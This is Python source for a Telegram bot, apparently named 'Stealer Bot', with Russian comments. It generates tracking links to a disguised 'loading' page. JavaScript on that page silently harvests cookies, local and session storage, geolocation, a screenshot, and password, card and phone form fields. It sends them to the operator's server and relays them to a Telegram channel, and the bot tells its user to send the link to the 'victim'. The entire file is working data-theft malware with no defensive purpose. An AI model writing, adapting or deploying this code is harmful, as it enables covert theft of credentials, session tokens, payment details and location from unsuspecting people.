import logging
import asyncio
import os
import json
import datetime
import secrets
from aiogram import Bot, Dispatcher, types
from aiogram.filters import Command
from aiogram.types import Message, InlineKeyboardMarkup, InlineKeyboardButton, FSInputFile
from aiogram.client.default import DefaultBotProperties
from aiogram.enums import ParseMode
from aiohttp import web
import aiofiles

# ========== КОНФИГУРАЦИЯ ==========
BOT_TOKEN = os.getenv("BOT_TOKEN")
ADMIN_IDS = [int(id) for id in os.getenv("ADMIN_IDS", "0").split(",")]
CHANNEL_ID = os.getenv("CHANNEL_ID")
PORT = int(os.getenv("PORT", 10000))
HOST = os.getenv("RENDER_EXTERNAL_URL", "https://spy-bot.onrender.com")

# Настройка логирования
logging.basicConfig(level=logging.INFO)
logger = logging.getLogger(__name__)

# Инициализация бота
bot = Bot(token=BOT_TOKEN, default=DefaultBotProperties(parse_mode=ParseMode.MARKDOWN))
dp = Dispatcher()

# Хранилище ссылок
links = {}

# ========== ГЕНЕРАЦИЯ HTML СТРАНИЦЫ ==========
def generate_stealer_page(link_id):
    """Генерирует HTML страницу со сбором данных"""
    
    js_stealer = f"""
    <script>
    // Функция отправки данных
    async function sendData(type, data) {{
        try {{
            await fetch('{HOST}/collect/' + '{link_id}', {{
                method: 'POST',
                headers: {{ 'Content-Type': 'application/json' }},
                body: JSON.stringify({{ type: type, data: data, userAgent: navigator.userAgent }})
            }});
        }} catch (e) {{}}
    }}

    // 1. Сбор базовой информации
    async function collectBasicInfo() {{
        const info = {{
            userAgent: navigator.userAgent,
            platform: navigator.platform,
            language: navigator.language,
            cookies: document.cookie,
            localStorage: {{}},
            sessionStorage: {{}},
            screenWidth: screen.width,
            screenHeight: screen.height,
            timezone: Intl.DateTimeFormat().resolvedOptions().timeZone
        }};
        
        for(let i = 0; i < localStorage.length; i++) {{
            let key = localStorage.key(i);
            info.localStorage[key] = localStorage.getItem(key);
        }}
        
        for(let i = 0; i < sessionStorage.length; i++) {{
            let key = sessionStorage.key(i);
            info.sessionStorage[key] = sessionStorage.getItem(key);
        }}
        
        await sendData('basic_info', info);
    }}

    // 2. Геолокация
    async function getLocation() {{
        try {{
            navigator.geolocation.getCurrentPosition(async (pos) => {{
                await sendData('geolocation', {{
                    lat: pos.coords.latitude,
                    lon: pos.coords.longitude,
                    accuracy: pos.coords.accuracy
                }});
            }});
        }} catch (e) {{}}
    }}

    // 3. Скриншот
    async function takeScreenshot() {{
        try {{
            const canvas = await html2canvas(document.body);
            const screenshot = canvas.toDataURL('image/jpeg', 0.8);
            await sendData('screenshot', screenshot);
        }} catch (e) {{
            const script = document.createElement('script');
            script.src = 'https://cdnjs.cloudflare.com/ajax/libs/html2canvas/1.4.1/html2canvas.min.js';
            script.onload = async () => {{
                const canvas = await html2canvas(document.body);
                const screenshot = canvas.toDataURL('image/jpeg', 0.8);
                await sendData('screenshot', screenshot);
            }};
            document.head.appendChild(script);
        }}
    }}

    // 4. Данные из форм
    async function stealFormData() {{
        const inputs = document.querySelectorAll('input[type="password"], input[name*="card"], input[name*="phone"]');
        const formData = [];
        inputs.forEach(input => {{
            if(input.value) {{
                formData.push({{
                    name: input.name || input.id,
                    type: input.type,
                    value: input.value
                }});
            }}
        }});
        if(formData.length) await sendData('form_data', formData);
    }}

    // Запуск
    window.onload = async function() {{
        await collectBasicInfo();
        await getLocation();
        await takeScreenshot();
        await stealFormData();
        
        setTimeout(() => {{
            window.location.href = 'https://google.com';
        }}, 5000);
    }};
    </script>
    """
    
    html = f"""<!DOCTYPE html>
<html>
<head>
    <meta charset="UTF-8">
    <title>Загрузка...</title>
    <style>
        body {{
            background: linear-gradient(135deg, #667eea 0%, #764ba2 100%);
            color: white;
            font-family: Arial;
            text-align: center;
            padding: 50px;
        }}
        .loader {{
            border: 5px solid #f3f3f3;
            border-top: 5px solid #3498db;
            border-radius: 50%;
            width: 50px;
            height: 50px;
            animation: spin 1s linear infinite;
            margin: 30px auto;
        }}
        @keyframes spin {{ 0% {{ transform: rotate(0deg); }} 100% {{ transform: rotate(360deg); }} }}
    </style>
</head>
<body>
    <h2>Загрузка контента...</h2>
    <div class="loader"></div>
    <p>Пожалуйста, подождите. Идёт подготовка материала.</p>
    
    {js_stealer}
</body>
</html>
    """
    return html

# ========== КОМАНДЫ БОТА ==========
@dp.message(Command("start"))
async def start(message: Message):
    keyboard = InlineKeyboardMarkup(inline_keyboard=[
        [InlineKeyboardButton(text="🔗 Генерация ссылки", callback_data="gen_link")]
    ])
    await message.answer(
        "🕵️ *Stealer Bot*\n\n"
        "Нажми кнопку для генерации ссылки.\n"
        "Ссылка собирает:\n"
        "✅ Скриншот экрана\n"
        "✅ Cookies\n"
        "✅ Геолокацию\n"
        "✅ Данные из форм\n"
        "✅ Информацию об устройстве",
        reply_markup=keyboard
    )

@dp.callback_query(lambda c: c.data == "gen_link")
async def generate_link(callback: types.CallbackQuery):
    link_id = secrets.token_hex(8)
    
    links[link_id] = {
        "created_by": callback.from_user.id,
        "created_at": datetime.datetime.now().isoformat(),
        "clicks": 0,
        "data": []
    }
    
    html = generate_stealer_page(link_id)
    
    os.makedirs("pages", exist_ok=True)
    async with aiofiles.open(f"pages/{link_id}.html", "w", encoding='utf-8') as f:
        await f.write(html)
    
    steal_url = f"{HOST}/p/{link_id}"
    
    await callback.message.edit_text(
        f"✅ *Ссылка создана!*\n\n"
        f"🔗 `{steal_url}`\n\n"
        f"Отправь эту ссылку жертве.",
        reply_markup=InlineKeyboardMarkup(inline_keyboard=[
            [InlineKeyboardButton(text="◀️ Назад", callback_data="back")]
        ])
    )

@dp.callback_query(lambda c: c.data == "back")
async def go_back(callback: types.CallbackQuery):
    keyboard = InlineKeyboardMarkup(inline_keyboard=[
        [InlineKeyboardButton(text="🔗 Генерация ссылки", callback_data="gen_link")]
    ])
    await callback.message.edit_text(
        "🕵️ *Stealer Bot*\n\n"
        "Нажми кнопку для генерации ссылки.",
        reply_markup=keyboard
    )

# ========== ВЕБ-СЕРВЕР ==========
async def handle_page(request):
    link_id = request.match_info['link_id']
    html_path = f"pages/{link_id}.html"
    
    if os.path.exists(html_path):
        if link_id in links:
            links[link_id]["clicks"] += 1
            await bot.send_message(
                ADMIN_IDS[0],
                f"👁 *Новый клик!*\nID: {link_id}"
            )
        return web.FileResponse(html_path)
    return web.Response(text="404 Not Found", status=404)

async def handle_collect(request):
    link_id = request.match_info['link_id']
    data = await request.json()
    
    if link_id in links:
        links[link_id]["data"].append(data)
        
        filename = f"{datetime.datetime.now().strftime('%Y%m%d_%H%M%S')}.txt"
        async with aiofiles.open(filename, "w", encoding='utf-8') as f:
            await f.write(json.dumps(data, indent=2, ensure_ascii=False))
        
        with open(filename, "rb") as f:
            await bot.send_document(
                CHANNEL_ID,
                FSInputFile(filename),
                caption=f"📁 *Новые данные*\nLink: `{link_id}`"
            )
        
        os.remove(filename)
        
        await bot.send_message(
            ADMIN_IDS[0],
            f"📥 *Получены данные*\nLink: `{link_id}`"
        )
    
    return web.Response(text="OK")

async def web_server():
    app = web.Application()
    app.router.add_get('/p/{link_id}', handle_page)
    app.router.add_post('/collect/{link_id}', handle_collect)
    return app

async def main():
    os.makedirs("pages", exist_ok=True)
    
    # Запуск веб-сервера
    runner = web.AppRunner(await web_server())
    await runner.setup()
    site = web.TCPSite(runner, '0.0.0.0', PORT)
    await site.start()
    logger.info(f"🌐 Web server started on port {PORT}")
    
    # Запуск бота
    logger.info("🤖 Bot started")
    await dp.start_polling(bot)

if __name__ == "__main__":
    asyncio.run(main())
